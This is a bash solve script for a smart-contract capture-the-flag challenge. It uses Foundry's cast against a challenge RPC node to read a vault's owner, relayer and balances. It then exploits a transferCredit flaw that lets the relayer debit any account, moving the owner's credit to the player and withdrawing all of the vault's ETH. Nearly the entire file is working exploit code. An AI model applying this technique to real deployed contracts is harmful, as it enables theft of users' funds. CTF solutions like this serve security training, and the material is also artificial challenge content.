#!/usr/bin/env bash
set -euo pipefail

# Usage:
#   RPC_URL=http://host:port SETUP_ADDRESS=0x... PRIVATE_KEY=0x... ./solve.sh
#
# If the challenge node exposes the player account as an unlocked account, omit
# PRIVATE_KEY and set PLAYER_ADDRESS instead.

: "${RPC_URL:?set RPC_URL to the challenge JSON-RPC URL}"
: "${SETUP_ADDRESS:?set SETUP_ADDRESS to the deployed Setup contract}"

CAST="${CAST:-$HOME/.config/.foundry/bin/cast}"
if [[ ! -x "$CAST" ]]; then
    CAST="$(command -v cast)"
fi

if [[ -n "${PRIVATE_KEY:-}" ]]; then
    PLAYER_ADDRESS="$($CAST wallet address --private-key "$PRIVATE_KEY")"
    SEND_AUTH=(--private-key "$PRIVATE_KEY")
else
    : "${PLAYER_ADDRESS:?set PLAYER_ADDRESS when PRIVATE_KEY is not supplied}"
    SEND_AUTH=(--unlocked --from "$PLAYER_ADDRESS")
fi

VAULT="$($CAST call --rpc-url "$RPC_URL" "$SETUP_ADDRESS" 'vault()(address)')"
OWNER="$($CAST call --rpc-url "$RPC_URL" "$VAULT" 'owner()(address)')"
RELAYER="$($CAST call --rpc-url "$RPC_URL" "$VAULT" 'relayer()(address)')"
AMOUNT="$($CAST balance --rpc-url "$RPC_URL" "$VAULT")"
OWNER_CREDIT="$($CAST call --json --rpc-url "$RPC_URL" "$VAULT" \
    'balances(address)(uint256)' "$OWNER" | \
    python3 -c 'import json, sys; print(json.load(sys.stdin)[0])')"

echo "player:       $PLAYER_ADDRESS"
echo "setup:        $SETUP_ADDRESS"
echo "vault:        $VAULT"
echo "vault owner:  $OWNER"
echo "relayer:      $RELAYER"
echo "vault ETH:    $AMOUNT wei"
echo "owner credit: $OWNER_CREDIT wei"

if [[ "${RELAYER,,}" != "${PLAYER_ADDRESS,,}" ]]; then
    echo "error: the supplied player is not this instance's relayer" >&2
    exit 1
fi
if ! python3 - "$OWNER_CREDIT" "$AMOUNT" <<'PY'
import sys
raise SystemExit(0 if int(sys.argv[1]) >= int(sys.argv[2]) else 1)
PY
then
    echo "error: owner credit is smaller than the amount held by the vault" >&2
    exit 1
fi

# transferCredit incorrectly lets the relayer debit *any* account.  Steal the
# Setup contract's accounting credit, then use the ordinary withdrawal path.
$CAST send --rpc-url "$RPC_URL" "${SEND_AUTH[@]}" "$VAULT" \
    'transferCredit(address,address,uint256)' \
    "$OWNER" "$PLAYER_ADDRESS" "$AMOUNT"

$CAST send --rpc-url "$RPC_URL" "${SEND_AUTH[@]}" "$VAULT" \
    'withdraw(uint256)' "$AMOUNT"

echo "vault balance: $($CAST balance --rpc-url "$RPC_URL" "$VAULT") wei"
echo "solved: $($CAST call --rpc-url "$RPC_URL" "$SETUP_ADDRESS" 'isSolved()(bool)')"
